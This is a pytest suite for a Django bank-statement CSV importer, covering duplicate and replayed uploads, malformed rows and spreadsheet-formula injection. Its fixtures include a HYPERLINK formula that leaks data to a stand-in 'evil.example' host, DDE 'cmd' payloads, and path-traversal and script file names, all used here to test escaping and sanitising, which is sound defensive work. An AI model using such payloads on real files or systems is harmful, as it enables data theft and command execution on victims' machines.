"""Statement imports under hostile or broken input.

Duplicate files and replays, spreadsheet formulas in bank text, and malformed
rows: none of them may create a transaction twice, change a stored value, or
let a partly broken file through.
"""

import pytest
from django.core.files.uploadedfile import SimpleUploadedFile

from modules.imports import csv_parser
from modules.imports.csv_parser import (
    ColumnMapping,
    CsvFileError,
    looks_like_formula,
    parse,
    spreadsheet_safe,
)
from modules.imports.models import ImportBatch, ImportStatus
from modules.imports.storage import reset_object_store
from modules.ledger.models import BankAccount, Transaction

pytestmark = pytest.mark.django_db

STATEMENT = (
    b"Date,Description,Amount\r\n"
    b"2026-11-02,Client payment,1500.00\r\n"
    b"2026-11-03,Coffee,-4.50\r\n"
    b"2026-11-03,Coffee,-4.50\r\n"
)
MAPPING = {
    "date_column": 0,
    "description_column": 1,
    "amount_column": 2,
    "date_format": "YYYY-MM-DD",
    "decimal_separator": ".",
    "delimiter": ",",
    "has_header": True,
}
SIMPLE = ColumnMapping(**MAPPING)

FORMULAS = [
    '=HYPERLINK("https://evil.example/?leak="&A1,"Refund")',
    "=cmd|' /C calc'!A0",
    "+1+1",
    "-2+3+cmd|' /C calc'!A0",
    "@SUM(1+1)*cmd|' /C calc'!A0",
    "=1+1",
]


@pytest.fixture(autouse=True)
def fresh_store():
    reset_object_store()
    yield
    reset_object_store()


@pytest.fixture
def accounts(org_a):
    return {
        "checking": BankAccount.objects.create(
            organization=org_a, display_name="Checking", currency="EUR"
        ),
        "savings": BankAccount.objects.create(
            organization=org_a, display_name="Savings", currency="EUR"
        ),
    }


@pytest.fixture
def accountant(as_user, people):
    return as_user(people["accountant"])


def url(org, *parts) -> str:
    return "/".join([f"/api/v1/orgs/{org.id}/imports", *map(str, parts)])


def upload(client, org, account, data=STATEMENT, name="november.csv"):
    return client.post(
        url(org),
        {"bank_account": str(account.id), "file": SimpleUploadedFile(name, data, "text/csv")},
        format="multipart",
    )


def preview(client, org, batch_id, **changes):
    return client.post(url(org, batch_id, "preview"), {**MAPPING, **changes}, format="json")


def commit(client, org, batch_id, key="abuse-key-0001"):
    return client.post(
        url(org, batch_id, "commit"), format="json", headers={"Idempotency-Key": key}
    )


def import_file(client, org, account, data=STATEMENT, key="abuse-key-0001"):
    batch_id = upload(client, org, account, data=data).json()["id"]
    preview(client, org, batch_id)
    return batch_id, commit(client, org, batch_id, key=key)


def csv_line(*cells: str) -> bytes:
    quoted = ['"' + c.replace('"', '""') + '"' for c in cells]
    return (",".join(quoted) + "\r\n").encode()


# --- Spreadsheet formulas ---------------------------------------------------


@pytest.mark.parametrize("text", FORMULAS)
def test_formula_text_is_kept_verbatim_and_flagged(text) -> None:
    data = b"Date,Description,Amount\r\n" + csv_line("2026-11-02", text, "-1.00")

    [row] = parse(data, SIMPLE, "EUR").rows

    assert row.description == text
    assert row.warnings == ("formula_like_description",)


def test_formula_hidden_behind_whitespace_is_still_flagged() -> None:
    data = b"Date,Description,Amount\r\n" + csv_line("2026-11-02", "\t \r\n=1+1", "-1.00")

    [row] = parse(data, SIMPLE, "EUR").rows

    assert row.description == "=1+1"
    assert row.warnings == ("formula_like_description",)


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("=1+1", "'=1+1"),
        ("+34 600 000 000", "'+34 600 000 000"),
        ("-4.50", "'-4.50"),
        ("@user", "'@user"),
        ("  =1+1", "'  =1+1"),
        ("\t=1+1", "'\t=1+1"),
        ("\u00a0=1+1", "'\u00a0=1+1"),
        ("Coffee = 4.50", "Coffee = 4.50"),
        ("Café", "Café"),
        ("", ""),
    ],
)
def test_spreadsheet_safe(text, expected) -> None:
    assert spreadsheet_safe(text) == expected
    assert looks_like_formula(text) == (expected != text)


def test_formula_rows_import_as_plain_text(accountant, org_a, accounts) -> None:
    data = b"Date,Description,Amount\r\n" + b"".join(
        csv_line(f"2026-11-{i + 1:02d}", text, "-1.00") for i, text in enumerate(FORMULAS)
    )
    data += csv_line("2026-11-20", "Client payment", "10.00")
    batch_id = upload(accountant, org_a, accounts["checking"], data=data).json()["id"]

    body = preview(accountant, org_a, batch_id).json()

    assert body["summary"]["warning_rows"] == len(FORMULAS)
    assert body["summary"]["can_commit"] is True
    assert [r["warnings"] for r in body["rows"]] == [["formula_like_description"]] * len(
        FORMULAS
    ) + [[]]

    assert commit(accountant, org_a, batch_id).status_code == 201
    stored = list(Transaction.objects.order_by("posted_on").values_list("description", flat=True))
    assert stored == [*FORMULAS, "Client payment"]


def test_formula_in_an_amount_cell_is_an_error_not_a_number(accountant, org_a, accounts):
    data = b"Date,Description,Amount\r\n" + csv_line("2026-11-02", "Refund", "=1+1")
    batch_id = upload(accountant, org_a, accounts["checking"], data=data).json()["id"]

    body = preview(accountant, org_a, batch_id).json()

    assert body["errors"] == [
        {
            "line": 2,
            "field": "amount",
            "code": "invalid_amount",
            "message": "Not an amount.",
            "value": "=1+1",
        }
    ]
    assert commit(accountant, org_a, batch_id).status_code == 422
    assert not Transaction.objects.exists()


@pytest.mark.parametrize(
    ("name", "expected"),
    [
        ("=cmd|' calc'!A0.csv", "_cmd__ calc__A0.csv"),
        ("../../etc/passwd", "passwd"),
        ("C:\\Users\\me\\statement.csv", "statement.csv"),
        ("<script>alert(1)</script>.csv", "script_.csv"),
        ("...", "statement.csv"),
    ],
)
def test_upload_file_names_are_reduced_to_safe_text(accountant, org_a, accounts, name, expected):
    body = upload(accountant, org_a, accounts["checking"], name=name).json()

    assert body["original_filename"] == expected
    batch = ImportBatch.objects.get(pk=body["id"])
    assert batch.storage_key == f"orgs/{org_a.id}/imports/{batch.content_sha256}.csv"


# --- Duplicate files and replays --------------------------------------------


def test_same_bytes_under_another_name_is_the_same_batch(accountant, org_a, accounts) -> None:
    first = upload(accountant, org_a, accounts["checking"], name="november.csv").json()

    again = upload(accountant, org_a, accounts["checking"], name="copy of november.csv")

    assert again.status_code == 200
    assert again.json()["id"] == first["id"]
    assert again.json()["original_filename"] == "november.csv"
    assert again.json()["replayed"] is True
    assert ImportBatch.objects.count() == 1


def test_uploading_a_committed_file_again_changes_nothing(accountant, org_a, accounts) -> None:
    batch_id, first = import_file(accountant, org_a, accounts["checking"])
    assert first.status_code == 201

    again = upload(accountant, org_a, accounts["checking"])
    assert again.status_code == 200
    assert again.json()["id"] == batch_id
    assert again.json()["status"] == ImportStatus.COMMITTED

    assert preview(accountant, org_a, batch_id).json()["code"] == "already_committed"
    replay = commit(accountant, org_a, batch_id)
    assert replay.status_code == 200
    assert replay["Idempotent-Replayed"] == "true"
    assert replay.json()["imported_count"] == 3
    assert Transaction.objects.count() == 3


def test_resaved_export_with_other_bytes_adds_nothing(accountant, org_a, accounts) -> None:
    import_file(accountant, org_a, accounts["checking"])
    # Same rows, re-saved by a spreadsheet: LF endings, BOM, padded cells.
    resaved = "\ufeff" + STATEMENT.decode().replace("\r\n", "\n").replace(",", " , ")
    batch_id, response = import_file(
        accountant, org_a, accounts["checking"], data=resaved.encode(), key="abuse-key-0002"
    )

    assert response.status_code == 201
    assert response.json()["imported_count"] == 0
    assert response.json()["duplicate_count"] == 3
    assert ImportBatch.objects.count() == 2
    assert Transaction.objects.count() == 3


def test_more_identical_rows_than_before_adds_only_the_extra(accountant, org_a, accounts):
    import_file(accountant, org_a, accounts["checking"])
    three_coffees = STATEMENT + b"2026-11-03,COFFEE,-4.50\r\n"

    _, response = import_file(
        accountant, org_a, accounts["checking"], data=three_coffees, key="abuse-key-0002"
    )

    assert response.json()["imported_count"] == 1
    assert Transaction.objects.filter(description__iexact="coffee").count() == 3


def test_same_rows_for_another_account_are_not_duplicates(accountant, org_a, accounts) -> None:
    import_file(accountant, org_a, accounts["checking"])
    other = STATEMENT + b"\r\n"  # other bytes, so it is a new batch

    _, response = import_file(
        accountant, org_a, accounts["savings"], data=other, key="abuse-key-0002"
    )

    assert response.json()["imported_count"] == 3
    assert Transaction.objects.filter(bank_account=accounts["savings"]).count() == 3


def test_duplicate_check_ignores_rows_of_other_organizations(as_user, people, org_a, org_b):
    mine = BankAccount.objects.create(organization=org_a, display_name="Mine", currency="EUR")
    theirs = BankAccount.objects.create(organization=org_b, display_name="Theirs", currency="EUR")
    import_file(as_user(people["outsider"]), org_b, theirs)

    _, response = import_file(as_user(people["accountant"]), org_a, mine, key="abuse-key-0002")

    assert response.json()["imported_count"] == 3
    assert Transaction.objects.filter(organization=org_a).count() == 3


# --- Malformed rows ---------------------------------------------------------


MIXED = (
    b"Date,Description,Amount\r\n"
    b"2026-11-02,Client payment,1500.00\r\n"  # 2 ok
    b"2026-02-30,Impossible date,-1.00\r\n"  # 3 date
    b"2026-11-04,,-1.00\r\n"  # 4 description
    b"2026-11-05,Only two cells\r\n"  # 5 missing columns
    b"2026-11-06,Rounded,-1.005\r\n"  # 6 inexact
    b"2026-11-07,Zero,0.00\r\n"  # 7 zero
    b"2026-11-08,Spaces in amount,1 2 3\r\n"  # 8 invalid amount
    b"not a date,,abc\r\n"  # 9 three errors
    b"2026-11-10,Extra cells are fine,-2.00,x,y\r\n"  # 10 ok
)


def test_mixed_file_reports_every_bad_line_and_imports_nothing(accountant, org_a, accounts):
    batch_id = upload(accountant, org_a, accounts["checking"], data=MIXED).json()["id"]

    body = preview(accountant, org_a, batch_id).json()

    assert [(e["line"], e["code"]) for e in body["errors"]] == [
        (3, "invalid_date"),
        (4, "empty_description"),
        (5, "missing_columns"),
        (6, "inexact_amount"),
        (7, "zero_amount"),
        (8, "invalid_amount"),
        (9, "invalid_date"),
        (9, "empty_description"),
        (9, "invalid_amount"),
    ]
    assert body["summary"] == {
        "data_rows": 9,
        "valid_rows": 2,
        "new_rows": 2,
        "duplicate_rows": 0,
        "error_rows": 7,
        "warning_rows": 0,
        "can_commit": False,
    }
    response = commit(accountant, org_a, batch_id)
    assert response.status_code == 422
    assert response.json()["details"] == {"error_count": 7}
    assert not Transaction.objects.exists()
    batch = ImportBatch.objects.get(pk=batch_id)
    assert batch.status == ImportStatus.PREVIEWED
    assert batch.idempotency_key is None


def test_error_values_are_truncated(accountant, org_a, accounts) -> None:
    long_amount = "9" * 500
    data = b"Date,Description,Amount\r\n" + csv_line("2026-11-02", "x" * 201, long_amount)
    batch_id = upload(accountant, org_a, accounts["checking"], data=data).json()["id"]

    errors = preview(accountant, org_a, batch_id).json()["errors"]

    assert [e["code"] for e in errors] == ["description_too_long", "invalid_amount"]
    assert all(len(e["value"]) == 40 for e in errors)


def test_broken_quoting_after_the_sample_fails_the_preview(accountant, org_a, accounts):
    rows = b"".join(b"2026-11-%02d,Row %d,-1.00\r\n" % (i, i) for i in range(1, 11))
    data = b"Date,Description,Amount\r\n" + rows + b'2026-11-20,"Unclosed,-1.00\r\n'
    upload_response = upload(accountant, org_a, accounts["checking"], data=data)
    assert upload_response.status_code == 201  # the first rows look fine

    response = preview(accountant, org_a, upload_response.json()["id"])

    assert response.status_code == 422
    assert response.json()["code"] == "malformed_csv"
    assert commit(accountant, org_a, upload_response.json()["id"]).status_code == 409
    assert not Transaction.objects.exists()


@pytest.mark.parametrize(
    ("data", "code"),
    [
        (b'Date,Description,Amount\r\n2026-11-02,"a"b,1.00\r\n', "malformed_csv"),
        (b"Date,Description,Amount\r\n2026-11-02,x,1.00\r\n" + b"y" * 200_000, "malformed_csv"),
        (b"Date,Description,Amount\r\n" * 2 + b"2026-11-02,\x00,1\r\n", "not_text"),
        (b"Date,Description,Amount\r\n2026-11-02,\xff\xfe,1\r\n", "encoding"),
        (b"\r\n\r\n,,\r\n", "no_rows"),
    ],
)
def test_file_level_damage_is_refused_whole(data, code) -> None:
    with pytest.raises(CsvFileError) as exc:
        parse(data, SIMPLE, "EUR")
    assert exc.value.code == code


def test_damaged_upload_is_refused_before_it_is_stored(accountant, org_a, accounts) -> None:
    data = b"Date,Description,Amount\r\n2026-11-02,x\x00,1.00\r\n"

    response = upload(accountant, org_a, accounts["checking"], data=data)

    assert response.status_code == 400
    assert response.json()["code"] == "not_text"
    assert not ImportBatch.objects.exists()


def test_rows_with_more_cells_than_the_column_limit_are_refused() -> None:
    wide = b"Date,Description,Amount\r\n2026-11-02,x,1.00" + b",z" * csv_parser.MAX_COLUMNS
    with pytest.raises(CsvFileError) as exc:
        parse(wide + b"\r\n", SIMPLE, "EUR")
    assert exc.value.code == "too_many_columns"
